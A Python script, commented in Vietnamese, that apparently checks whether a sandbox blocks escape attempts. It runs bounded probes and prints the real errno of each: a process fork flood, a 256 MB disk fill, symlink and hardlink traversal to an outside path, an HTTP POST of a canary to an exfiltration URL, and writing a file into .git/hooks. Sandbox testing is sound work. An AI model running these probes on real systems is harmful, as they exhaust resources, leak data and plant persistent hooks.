"""Chẩn đoán cho bài 3.4: in errno/thông điệp THẬT của từng probe (chạy trong sandbox hoặc container).

Mỗi mục in: tên, kết quả của probe gốc, và lỗi thật của thao tác bị chặn. Có giới hạn, an toàn ngoài sandbox.
python3 diag.py <canary>
"""
import errno
import json
import os
import subprocess
import sys
import urllib.error
import urllib.request

sys.path.insert(0, os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "..", "probes"))
import probes as P  # noqa: E402

out = {}


def err(e):
    return {"type": type(e).__name__, "errno": getattr(e, "errno", None),
            "errname": errno.errorcode.get(getattr(e, "errno", None) or 0), "msg": str(e)}


# fork: tạo bao nhiêu process trước khi lỗi
procs, e = [], None
try:
    for _ in range(500):
        procs.append(subprocess.Popen(["sleep", "3"]))
except OSError as ex:
    e = err(ex)
finally:
    for p in procs:
        p.kill(); p.wait()
out["fork_bomb"] = {"spawned_before_error": len(procs), "error": e, "probe": P.fork_probe()}

# disk: ghi tối đa 256 MB vào chỗ ghi được đầu tiên
path = os.environ.get("D24_FILL_PATH") or P._writable_path(["/tmp", P.WORKSPACE])
res, written = None, 0
if path:
    try:
        with open(path, "wb") as f:
            for _ in range(256):
                f.write(os.urandom(1 << 20)); f.flush(); written += 1
    except OSError as ex:
        res = err(ex)
    finally:
        if os.path.isfile(path):
            os.remove(path)
out["disk_fill"] = {"path": path, "mb_written": written, "error": res, "probe": P.disk_probe()}

# symlink / hardlink: lỗi ở lúc tạo link hay lúc ghi xuyên link?
for name, mk, fn in (("symlink_traversal", os.symlink, P.symlink_probe), ("hard_link", os.link, P.hardlink_probe)):
    link = os.path.join(P.WORKSPACE, "diag_link")
    d = {"outside_exists": os.path.exists(P.OUTSIDE)}
    try:
        mk(P.OUTSIDE, link); d["create_link"] = "ok"
        try:
            with open(link, "a") as f:
                f.write("")                       # ghi 0 byte: chỉ thử quyền mở, không đổi nội dung
            d["open_for_write"] = "ok"
        except OSError as ex:
            d["open_for_write"] = err(ex)
    except OSError as ex:
        d["create_link"] = err(ex)
    finally:
        if os.path.lexists(link):
            os.remove(link)
    d["probe"] = fn()
    out[name] = d

# exfil
try:
    r = urllib.request.urlopen(P.EXFIL_URL, data=(sys.argv[1] if len(sys.argv) > 1 else "x").encode(), timeout=3)
    out["exfiltration"] = {"http": r.status, "probe": "see run"}
except urllib.error.HTTPError as ex:
    out["exfiltration"] = {"http": ex.code, "reason": ex.reason, "error": err(ex)}
except OSError as ex:
    out["exfiltration"] = {"error": err(ex)}
out["exfiltration"]["probe"] = P.exfil_probe(sys.argv[1] if len(sys.argv) > 1 else "x")

# hook: đối chứng workspace + lỗi thật ở .git/hooks
hook = {"git_dir_preexisting": os.path.isdir(os.path.join(P.WORKSPACE, ".git")),
        "hooks_dir_preexisting": os.path.isdir(os.path.join(P.WORKSPACE, ".git", "hooks"))}
hook["probe"] = P.hook_probe()
tgt = os.path.join(P.WORKSPACE, ".git", "hooks", "d24-diag")
try:
    os.makedirs(os.path.dirname(tgt), exist_ok=True)
    open(tgt, "w").write("# x\n"); hook["write_hook"] = "ok"
except OSError as ex:
    hook["write_hook"] = err(ex)
finally:
    if os.path.exists(tgt):
        os.remove(tgt)
out["git_hook_persistence"] = hook

print(json.dumps(out, indent=2, ensure_ascii=False))
